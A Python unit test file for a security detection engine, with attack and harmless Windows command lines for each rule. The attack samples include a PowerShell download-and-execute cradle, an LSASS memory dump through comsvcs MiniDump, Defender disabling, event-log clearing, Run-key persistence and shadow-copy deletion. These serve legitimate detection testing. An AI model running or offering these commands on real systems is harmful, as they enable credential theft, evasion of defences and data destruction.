import base64
import unittest
from datetime import datetime, timezone

from engine.detection.engine import detect
from engine.models.event import SecurityEvent


def encoded(text: str) -> str:
    return base64.b64encode(text.encode("utf-16-le")).decode()


DOWNLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"

# rule, attack examples, harmless examples. Each example is (process, command line, extra fields).
CASES = {
    "DET-PS-001": (
        [("powershell.exe", f"powershell.exe {switch} AAAA", {})
         for switch in ("-e", "-ec", "-en", "-enc", "-encod", "-EncodedCommand", "/enc", "\u2013enc")]
        + [("update.exe", "update.exe -enc AAAA", {"original_file_name": "PowerShell.EXE"}),
           ("pwsh-copy.exe", "x -enc AAAA", {"original_file_name": "pwsh.dll"})],
        [("powershell.exe", "powershell.exe -ep bypass", {}),
         ("powershell.exe", "powershell.exe -ExecutionPolicy RemoteSigned", {}),
         ("powershell.exe", "powershell.exe -File build.ps1 -e production", {}),
         ("powershell.exe", "powershell.exe -Command Out-File a.txt -Encoding utf8", {})],
    ),
    "DET-PS-002": (
        [("powershell.exe", "powershell -exec bypass -win hidden", {}),
         ("powershell.exe", "powershell -ex Bypass -w 1", {}),
         ("powershell.exe", "powershell -noni -w hid -c x", {})],
        [("powershell.exe", "powershell -w 1", {}),
         ("powershell.exe", "powershell -File a.ps1 -ep bypass -w hidden", {})],
    ),
    "DET-PS-003": (
        [("powershell.exe", f'powershell -Command "{DOWNLOAD}"', {}),
         ("pwsh.exe", "pwsh -c irm http://example.invalid/a | iex", {}),
         ("powershell.exe", f"powershell -enc {encoded(DOWNLOAD)}", {})],
        [("powershell.exe", "powershell -c iwr http://example.invalid/a -OutFile a.zip", {}),
         ("notepad.exe", "notepad iex irm", {})],
    ),
    "DET-OFFICE-001": (
        [("powershell.exe", f'powershell -Command "{DOWNLOAD}"', {"parent_process": "WINWORD.EXE"}),
         ("powershell.exe", "powershell -enc AAAA", {"parent_process": "EXCEL.EXE"}),
         ("svc.exe", "svc.exe /c a.bat", {"parent_process": "ONENOTE.EXE", "original_file_name": "Cmd.Exe"})],
        [("splwow64.exe", "splwow64.exe 12288", {"parent_process": "WINWORD.EXE"})],
    ),
    "DET-CRED-002": (
        [("rundll32.exe", r"rundll32.exe C:\windows\system32\comsvcs.dll, MiniDump 624 C:\t\l.dmp full", {}),
         ("rundll32.exe", "rundll32 comsvcs.dll #24 624 a.dmp full", {}),
         ("rundll32.exe", "rundll32 comsvcs.dll,#+000024 624 a.dmp full", {})],
        [("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL appwiz.cpl", {}),
         ("rundll32.exe", "rundll32.exe comsvcs.dll,#240", {})],
    ),
    "DET-DEFENSE-001": (
        [("powershell.exe", f"powershell -e {encoded('Set-MpPreference -DisableRealtimeMonitoring $true')}", {})],
        [("powershell.exe", f"powershell -e {encoded('Get-MpPreference')}", {})],
    ),
    "DET-DEFENSE-002": (
        [("wevtutil.exe", "wevtutil cl Security", {}),
         ("wevtutil.exe", "wevtutil.exe clear-log System", {}),
         ("powershell.exe", "powershell -c Clear-EventLog -LogName Security", {})],
        [("wevtutil.exe", "wevtutil el", {}), ("wevtutil.exe", "wevtutil qe Security /c:5", {}),
         ("powershell.exe", "powershell -c Get-EventLog Security", {})],
    ),
    "DET-DEFENSE-003": (
        [("update.exe", "update.exe", {"original_file_name": "RUNDLL32.EXE"})],
        [("rundll32.exe", "rundll32.exe", {"original_file_name": "RUNDLL32.EXE"}),
         ("pwsh.exe", "pwsh.exe", {"original_file_name": "pwsh.dll"}),
         ("chrome.exe", "chrome.exe", {"original_file_name": "chrome.exe"}),
         ("update.exe", "update.exe", {})],
    ),
    "DET-PERSIST-002": (
        [("powershell.exe",
          r"powershell Set-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name a -Value b", {}),
         ("powershell.exe",
          r"powershell New-ItemProperty -Path 'HKLM:\Software\Microsoft\Windows\CurrentVersion\RunOnce' -Name a", {})],
        [("powershell.exe", r"powershell Get-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run", {}),
         ("powershell.exe", r"powershell Set-ItemProperty HKCU:\Software\Demo -Name Run -Value 1", {})],
    ),
    "DET-IMPACT-001": (
        [("vssadmin.exe", "vssadmin delete shadows /all /quiet", {}),
         ("wmic.exe", "wmic shadowcopy delete", {}),
         ("wbadmin.exe", "wbadmin delete catalog -quiet", {}),
         ("bcdedit.exe", "bcdedit /set {default} recoveryenabled No", {})],
        [("vssadmin.exe", "vssadmin list shadows", {}),
         ("bcdedit.exe", "bcdedit /set {default} recoveryenabled Yes", {}),
         ("wbadmin.exe", "wbadmin get versions", {})],
    ),
}


def event(process, command_line, fields):
    return SecurityEvent(
        event_id="e", timestamp=datetime(2026, 12, 1, tzinfo=timezone.utc), source_type="sysmon",
        category="process_creation", process=process, command_line=command_line, **fields,
    )


class RuleEvasionTests(unittest.TestCase):
    def test_attack_and_harmless_examples(self) -> None:
        for rule, (attacks, harmless) in CASES.items():
            for expected, examples in ((True, attacks), (False, harmless)):
                for example in examples:
                    with self.subTest(rule=rule, expected=expected, command=example[1]):
                        found = {item.rule_id for item in detect(event(*example))}
                        self.assertEqual(rule in found, expected)

    def test_decoded_command_is_shown_as_evidence(self) -> None:
        found = detect(event("powershell.exe", f"powershell -enc {encoded(DOWNLOAD)}", {}))[0]
        self.assertEqual(found.evidence["decoded_command"], DOWNLOAD)

    def test_payloads_that_cannot_be_decoded_are_still_detected(self) -> None:
        for payload in ("A", "!!!!", "/////w==", ""):
            with self.subTest(payload=payload):
                found = detect(event("powershell.exe", f"powershell -enc {payload}", {}))
                self.assertEqual([item.rule_id for item in found], ["DET-PS-001"])
                self.assertNotIn("decoded_command", found[0].evidence)

    def test_long_command_lines_are_checked_quickly(self) -> None:
        import time
        for text in ("comsvcs " * 4000, "set-itemproperty " * 2000, "shadowcopy " * 3000, "-en " * 8000):
            started = time.perf_counter()
            for process in ("powershell.exe", "rundll32.exe", "wmic.exe"):
                detect(event(process, text[:32000], {}))
            self.assertLess(time.perf_counter() - started, 0.5)


if __name__ == "__main__":
    unittest.main()
